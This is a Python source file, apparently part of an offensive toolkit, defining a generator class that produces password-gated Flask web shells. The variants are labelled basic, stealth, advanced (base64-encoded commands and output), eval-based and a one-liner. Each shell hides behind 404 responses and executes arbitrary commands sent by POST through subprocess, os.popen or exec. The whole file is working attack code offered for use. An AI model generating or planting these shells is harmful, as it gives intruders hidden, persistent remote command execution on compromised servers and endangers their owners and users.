"""
Python web shell generator for Flask/Django/WSGI applications.
"""

import base64
import random

from .base_generator import BaseShellGenerator


class PythonShellGenerator(BaseShellGenerator):
    """Generate Python web shells."""

    def get_language_name(self) -> str:
        return "Python"

    def get_file_extension(self) -> str:
        return ".py"

    def generate_basic_shell(self) -> str:
        """Generate a basic Python shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""#!/usr/bin/env python3
import hashlib
import subprocess
from flask import Flask, request

app = Flask(__name__)

@app.route('/', methods=['POST'])
def shell():
    if '{pass_var}' not in request.form:
        return '', 404

    pass_input = request.form['{pass_var}']
    if hashlib.md5(pass_input.encode()).hexdigest() != '{pass_hash}':
        return '', 404

    if '{cmd_var}' in request.form:
        try:
            result = subprocess.check_output(
                request.form['{cmd_var}'],
                shell=True,
                stderr=subprocess.STDOUT
            ).decode()
            return result
        except Exception as e:
            return str(e)
    return ''

if __name__ == '__main__':
    app.run(debug=False)
"""

    def generate_stealth_shell(self) -> str:
        """Generate a stealth Python shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("sha1" if self.obfuscation_level >= 2 else "md5")
        hash_method = "sha1" if self.obfuscation_level >= 2 else "md5"

        return f"""#!/usr/bin/env python3
import hashlib
import subprocess
import os
from flask import Flask, request

app = Flask(__name__)

@app.route('/', methods=['POST'])
def shell():
    if '{pass_var}' not in request.form:
        return '', 404

    pass_input = request.form['{pass_var}']
    if hashlib.{hash_method}(pass_input.encode()).hexdigest() != '{pass_hash}':
        return '', 404

    if '{cmd_var}' in request.form:
        try:
            result = subprocess.check_output(
                request.form['{cmd_var}'],
                shell=True,
                stderr=subprocess.STDOUT,
                timeout=30
            ).decode('utf-8', errors='ignore')
            return result
        except subprocess.TimeoutExpired:
            return 'Timeout'
        except Exception as e:
            try:
                result = os.popen(request.form['{cmd_var}']).read()
                return result
            except:
                return str(e)
    return ''

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
"""

    def generate_advanced_shell(self) -> str:
        """Generate advanced Python shell with encoding."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("sha256")

        return f"""#!/usr/bin/env python3
import hashlib
import subprocess
import base64
from flask import Flask, request

app = Flask(__name__)

@app.route('/', methods=['POST'])
def shell():
    if '{pass_var}' not in request.form:
        return '', 404

    pass_input = request.form['{pass_var}']
    if hashlib.sha256(pass_input.encode()).hexdigest() != '{pass_hash}':
        return '', 404

    if '{cmd_var}' in request.form:
        try:
            cmd = base64.b64decode(request.form['{cmd_var}']).decode()
            result = subprocess.check_output(
                cmd,
                shell=True,
                stderr=subprocess.STDOUT
            )
            return base64.b64encode(result).decode()
        except Exception as e:
            return base64.b64encode(str(e).encode()).decode()
    return ''

if __name__ == '__main__':
    app.run(debug=False)
"""

    def generate_eval_shell(self) -> str:
        """Generate eval-based Python shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""#!/usr/bin/env python3
import hashlib
from flask import Flask, request

app = Flask(__name__)

@app.route('/', methods=['POST'])
def shell():
    if '{pass_var}' not in request.form:
        return '', 404

    pass_input = request.form['{pass_var}']
    if hashlib.md5(pass_input.encode()).hexdigest() != '{pass_hash}':
        return '', 404

    if '{cmd_var}' in request.form:
        try:
            exec(request.form['{cmd_var}'])
        except Exception as e:
            return str(e)
    return ''

if __name__ == '__main__':
    app.run(debug=False)
"""

    def generate_oneliner(self) -> str:
        """Generate one-liner Python shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""from flask import*;a=Flask(__name__);@a.route('/',methods=['POST'])
def s():import hashlib,subprocess;return subprocess.check_output(request.form['{cmd_var}'],shell=True).decode()if'{pass_var}'in request.form and hashlib.md5(request.form['{pass_var}'].encode()).hexdigest()=='{pass_hash}'else''
if __name__=='__main__':a.run()
"""
